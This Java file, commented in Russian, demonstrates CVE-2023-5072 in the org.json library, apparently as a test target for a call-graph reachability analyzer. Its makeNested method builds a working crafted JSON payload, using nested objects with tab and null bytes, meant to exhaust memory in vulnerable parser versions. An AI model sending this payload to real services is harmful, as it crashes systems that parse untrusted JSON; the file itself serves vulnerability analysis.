package org.jsonbug.demo;

import org.json.JSONObject;
import org.json.JSONTokener;

/**
 * Демонстрация CVE-2023-5072 — DoS в org.json:json &lt;= 20230618.
 *
 * Цепочка вызовов, воспроизводимая анализатором достижимости:
 *
 *   App.main(String[])
 *     → Bug.demonstrateBug()                      ← этот класс
 *       → Bug.parseJson(String)                   ← этот класс
 *         → JSONObject.JSONObject(String)          ← org.json (уязвимый)
 *           → JSONObject.JSONObject(JSONTokener)   ← org.json (уязвимый sink)
 *
 * JSONObject(String) внутри вызывает JSONObject(JSONTokener) —
 * именно в токенайзере происходит неограниченное выделение памяти.
 * Оба конструктора должны быть видны в call graph анализатора.
 */
public class Bug {

    /**
     * Генерирует вредоносный вложенный JSON и передаёт его в parseJson.
     * Соответствует узлу Bug.demonstrateBug() в цепочке вызовов.
     */
    public void demonstrateBug() {
        // Вредоносная строка: ~367 байт, вызывает OOM в уязвимом парсере
        String maliciousInput = makeNested(30);

        System.out.printf("Input length: %d bytes%n", maliciousInput.length());
        System.out.println("Calling parseJson — expect OutOfMemoryError on vulnerable versions...");

        parseJson(maliciousInput);
    }

    /**
     * Принимает строку и парсит её как JSON через new JSONObject(String).
     * Соответствует узлу Bug.parseJson(String) в цепочке вызовов.
     *
     * Внутри JSONObject(String) автоматически создаётся JSONTokener
     * и вызывается JSONObject(JSONTokener) — второй уязвимый узел цепочки.
     *
     * @param source JSON-строка (потенциально вредоносная)
     */
    public void parseJson(String source) {
        // JSONObject(String) → JSONObject(JSONTokener) — оба конструктора
        // попадают в call graph и должны быть помечены как REACHABLE.
        JSONObject result = new JSONObject(source);
        System.out.println("Parsed keys: " + result.keySet());
    }

    // --- вспомогательный метод ---

    /**
     * Рекурсивно строит вложенную JSON-строку.
     * \t\0 между ключом и значением обходит проверку парсера,
     * заставляя его войти в петлю с неограниченным выделением памяти.
     *
     * @param depth глубина вложенности (30 достаточно для OOM)
     */
    private static String makeNested(int depth) {
        if (depth == 0) {
            return "{\"a\":1}";
        }
        return "{\"a\":1;\t\0" + makeNested(depth - 1) + ":1}";
    }
}
